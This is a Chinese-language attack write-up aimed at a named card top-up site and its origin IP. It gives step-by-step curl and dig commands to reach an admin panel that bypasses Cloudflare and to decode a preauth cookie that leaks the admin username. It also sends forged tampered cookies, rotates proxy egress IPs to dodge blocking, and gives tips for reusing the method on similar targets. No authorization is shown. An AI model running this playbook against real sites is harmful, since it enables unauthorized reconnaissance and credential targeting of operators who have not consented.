# 卡源运营后台「CDK Control」经未代理子域直连源站暴露 + preauth Cookie 明文泄露管理员账号

## 一句话

主品牌域名前置 Cloudflare，但其中 `cdk.<主域>` 被单独解析到源站 `43.129.171.68`（非 CF 段，随机子域无 A 记录 ⇒ 非泛解析）。直连该 vhost 即返回一套与商城完全独立的「CDK Control」充值任务后台登录页（`/login`，200 / 2196B / `Server: nginx`，无 `cf-ray`）。该后台管理兑换凭证明文（`cardSecretUrl`）、上游渠道密钥（`providerKeyUrl`）、审计日志（`auditUrl`）、CDK 库存与充值任务（`spaceCdkInventoryIds`、`/task-events`、`/routing-v2/cards/{id}/delete`）。

同页下发的 `__Host-cdk_control_preauth` 是「`base64(明文 JSON)` + `.` + `32B HMAC`」两段式：payload 完全不加密，任何匿名访客 base64 解第一段即可读出管理员账号名（`cdkadmin`）、`authVersion`、`csrf`、`exp`、`nonce`。鉴权闸本身扎实（5 种篡改 payload 全部 302，登录需口令 + TOTP 双因子），故本条只定级为「高价值暴露面 + 凭据相关明文泄露」，**不主张鉴权绕过**。

## 前置条件

- 零账号 / 零 Cookie / 零 Token；只需能解析并访问 `cdk.<主域>:443`。
- curl 一律 `--noproxy '*'` 直连；本机/平台 mitm 代理会改写或截断响应，是本类目标第一假阴性来源。
- 出口 IP 未被源站拉黑（本轮平台代理池 rotate 后出口 `96.234.38.242` 可用；被封时换出口再试）。
- 串行间隔 ≥2s，全程只读 GET。**不要提交登录表单、不要做口令尝试**——登录为口令+TOTP 双因子，盲试无意义且会触发风控。

## 复现步骤

### 1) 子域解析定性：找出被单独摘出 CDN 的 vhost

```bash
D=airdrop-topup.com
dig +short A cdk.$D @1.1.1.1
dig +short A cdk.$D @8.8.8.8
# 通配符对照（必做，否则无法排除 *.域名 泛解析）
dig +short A cdk-wildcard-probe-$(date +%s).$D @1.1.1.1
```

判据：
- 双解析器返回同一 IP，且该 IP 不属于 Cloudflare 段（`104.x` / `172.67.x` / `188.114.x`）；
- 随机子域查询为空（NXDOMAIN / 无 A）⇒ 不是泛解析，`cdk` 是刻意单独解析的记录；
- 再确认 `Server: nginx`、响应头无 `cf-ray` / `cf-cache-status` / `server: cloudflare` ⇒ 打到源站本体。

### 2) 直取后台登录页（主判据）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" -D hdr.txt -o login.html \
  -w '%{http_code} %{size_download}\n' https://cdk.airdrop-topup.com/login
grep -iE '^(HTTP/|server:|content-length:|set-cookie:)' hdr.txt
grep -o '<title>[^<]*' login.html
```

判据：
- `HTTP/1.1 200`、`Content-Length: 2196`、`Content-Type: text/html; charset=utf-8`；
- `Server: nginx`，无 `cf-ray`；
- 标题为「安全登录 · CDK Control」；
- `Set-Cookie: __Host-cdk_control_preauth=<payload>.<sig>; Path=/; HttpOnly; SameSite=Lax; Max-Age=600; Secure`。

### 3) 解 preauth Cookie（本条核心泄露点）

```bash
# 取出 cookie 值
CK=$(python3 - <<'EOF'
import re
h = open('hdr.txt','rb').read().decode('latin1')
m = re.search(r'(?im)^set-cookie:\s*__Host-cdk_control_preauth=([^;\r\n]+)', h)
print(m.group(1) if m else '')
EOF
)
echo "cookie len=${#CK}"; echo "${CK%%.*}" | wc -c
# 第一段按 urlsafe base64 解（若解出乱码，先 tr '_-' '/+' 再补齐 '='）
echo "${CK%%.*}" | tr '_-' '/+' | base64 -d 2>/dev/null; echo
```

期望（实测）：

```json
{"username":"cdkadmin","authVersion":4,"kind":"preauth","csrf":"<32位随机>","exp":1794422126439,"nonce":"<12位随机>"}
```

判据：
- 第一段能直接 base64 解成合法 JSON（不是 JWE、不是密文、不是签名票据）⇒ 明文可读；
- JSON 含 `username` / `authVersion` / `kind=preauth` / `csrf` / `exp`；
- 第二段为 32 字节 HMAC 的 base64（约 44 字符），仅用于服务端验签，**不要去改它**。

### 4) 零 Cookie 读前端 bundle，证明控制面价值

```bash
curl -sS -k --noproxy '*' -A "$UA" -o app.js \
  -w '%{http_code} %{size_download} %{content_type}\n' \
  'https://cdk.airdrop-topup.com/assets/app.js?v=<从 login.html 的 script src 取构建号>'
grep -oE 'cardSecretUrl|providerKeyUrl|auditUrl|spaceCdkInventoryIds|/task-events|/routing-v2/cards/[^"'"'"']*' app.js | sort -u
```

判据：`200` + `text/javascript` + 约 70KB（实测 70293B），零 Cookie 可读；命中上述字面量 ⇒ 该后台具备兑换凭证明文（`cardSecretUrl`）、上游渠道密钥（`providerKeyUrl`）、审计（`auditUrl`）、CDK 库存（`spaceCdkInventoryIds`）与充值任务事件（`/task-events`）管理面，属于高价值卡源控制面。

### 5) 鉴权闸阴性对照（必做，防把「能解码」误报成「能绕过」）

构造 5 种篡改 payload，各自拼回**原签名**后打根路径：

```bash
for P in \
  '<改 kind=session 的 base64>' \
  '<改 username=admin 的 base64>' \
  '<延长 exp 的 base64>' \
  '<零签名：payload.>' \
  '<原样 payload>'; do
  curl -sS -k --noproxy '*' -o /dev/null -D - \
    -H "Cookie: __Host-cdk_control_preauth=$P.<原签名>" \
    https://cdk.airdrop-topup.com/ | head -4
done
```

判据：全部 `HTTP/1.1 302 Found` + `Location: /login?error=%E8%AF%B7%E5%85%88%E7%99%BB%E5%BD%95%E3%80%82`、`Content-Length: 0`。⇒ 服务端确实校验 HMAC，不存在「只解 payload 不验签」的绕过；本条只能作为信息暴露，不能升级为认证绕过。

## 判据汇总

| 观察 | 结论 |
|---|---|
| 双解析器同 IP，且不在 CF 段 | 子域直指源站 |
| 随机子域无 A 记录 | 非泛解析，属刻意单列记录 |
| `200` + `Server: nginx` + 无 `cf-ray` | 打到源站本体，不是 CF 边缘 |
| `/login` 返回独立后台页并下发 `__Host-cdk_control_preauth` | 全新、与商城独立的卡源控制面暴露 |
| Cookie 第一段 base64 解出 `username=cdkadmin` | preauth 明文泄露管理员账号名与认证版本 |
| 零 Cookie 可读 app.js 且含 `cardSecretUrl` / `providerKeyUrl` | 控制面管理兑换凭证/上游密钥，价值高 |
| 5 种篡改 Cookie 全部 302 | 鉴权闸有效，不构成绕过 |

## 常见失败原因

1. **走代理或漏了 `--noproxy '*'`**：拿到 CF 边缘页 / 代理改写页 → 全阴性。这是最快踩到的坑。
2. **出口 IP 被源站拉黑**：连续 403/000/超时 → 换出口（`proxy_pool_control rotate`）后重跑第 2 步。
3. **只查主域不查子域**：主站 DNS 全在 Cloudflare，看不出任何源站线索；必须逐个候选子域解析并与随机子域做通配符对照。
4. **DNS 缓存/污染导致误判**：必须双解析器（`@1.1.1.1` 与 `@8.8.8.8`）一致才算数。
5. **直连 IP 不带 Host/SNI**：nginx `default_server` 会返回别的站点，误判「不是目标」；用 `--resolve <host>:443:<IP>` 或 `-H "Host: <host>"`。
6. **把「解出 username」当成认证绕过**：本条 5 种篡改全部 302，服务端真验签；报告只能写信息暴露。
7. **`__Host-` 前缀 Cookie 的坑**：该前缀要求 Secure + host-only + Path=/；以裸 IP 或换 Host 复访时客户端会丢弃，必须用原域名访问。
8. **提交登录表单做「验证」**：双因子 + 有风控，既拿不到结果又留噪音；本条不需要任何登录动作。

## 影响与边界

- **已证明**：未走 CDN 的子域 vhost 直连源站暴露独立卡源控制面；`/login` 下发的 preauth Cookie 第一段为明文 JSON，匿名可读管理员账号名（`cdkadmin`）、`authVersion`、`csrf`、`exp`；零 Cookie 可读前端 bundle 中的管理端点与敏感字段名（兑换凭证/上游渠道密钥/审计/CDK 库存）。
- **未证明**：任何登录成功或鉴权绕过；未取得口令、TOTP 种子；未读取任何后台业务数据。
- **定级理由**：高价值暴露面 + 凭据相关明文泄露（可用于后续口令/钓鱼/社工定向，及精确绘制卡源控制面），但鉴权闸有效，故 medium。

## 复用提示

- 打「卡源 / 发卡 / 代充 / 兑换」类目标时，把「全子域 dig + 非 CF 段筛选 + 随机子域通配符对照 + 逐 vhost 直连」当例行步骤；经常能挖出主站之外从未被覆盖的独立后台。
- 见到自研 `__Host-<name>_preauth` / `preauth` / `pending_auth` 一类 Cookie，先看是不是「base64(JSON).HMAC」两段式：只解第一段（只读），经常能直接读出管理员用户名、认证版本、CSRF 与过期时间。
- 若解出来是 JWE/密文则本条不适用；此时改去看 `/assets/*.js` bundle 里的接口与字段名，通常同样零 Cookie 可读。